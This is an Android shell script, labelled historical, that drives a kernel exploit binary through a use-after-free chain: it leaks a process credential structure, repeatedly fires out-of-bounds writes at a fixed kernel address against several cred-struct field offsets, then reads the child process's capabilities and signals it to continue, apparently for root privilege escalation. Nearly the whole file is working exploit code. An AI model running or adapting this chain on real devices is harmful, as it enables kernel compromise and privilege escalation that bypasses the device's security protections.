#!/system/bin/sh
# HISTORICAL: early pure-shell test chain with the fixed call-site leak and
# live OOB probe. Superseded by ksu_chain.sh and the current engine; kept for
# reference only. 现行链见 README.md / KSU-CHAIN.md / CHAIN-PRINCIPLES.md.
BIN=/data/local/tmp/ek56661
PROG=/data/local/tmp/uaf_progress
rm -f /data/local/tmp/credinfo /data/local/tmp/credchild_* /data/local/tmp/execprobe_* "$PROG"
echo "enforce_before=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
"$BIN" chain2 --attempts 1 --gate 0 --wtarg credleak
cat /data/local/tmp/credinfo 2>/dev/null
TOKEN=$(cut -d' ' -f1 /data/local/tmp/credinfo 2>/dev/null)
CPID=$(cut -d' ' -f2 /data/local/tmp/credinfo 2>/dev/null)
echo "token=$TOKEN cpid=$CPID"
fired() { grep -c "safe_fired" "$PROG" 2>/dev/null; }
for off in 0x28 0x34 0x44; do
  BEFORE=$(fired)
  n=0
  while [ "$n" -lt 4 ]; do
    n=$((n+1))
    "$BIN" chain2 --attempts 200 --gate 0 --safegate 1 --skbhost 1 --wtarg "credinfo:$off" --faddr 0xffffff8900000000 --target coremode
    AFTER=$(fired)
    if [ "$AFTER" -gt "$BEFORE" ]; then
      echo "=== FIELD $off HIT run=$n (fired $BEFORE -> $AFTER) ==="
      break
    fi
    echo "=== FIELD $off miss run=$n ==="
  done
  echo "--- child caps after $off:"
  grep -E "Cap(Bnd|Prm|Eff)" "/proc/$CPID/status" 2>&1
done
if [ -n "$TOKEN" ]; then
  echo 1 > "/data/local/tmp/credchild_go_$TOKEN"
  echo "=== GO WRITTEN for $TOKEN ==="
  sleep 10
  echo ===CHILD_REPORT
  cat "/data/local/tmp/credchild_$TOKEN.txt" 2>&1
  echo ===EXECPROBE
  cat "/data/local/tmp/execprobe_$TOKEN.txt" 2>&1
  echo ===MODULES
  lsmod | grep ek56661
fi
echo DONE22
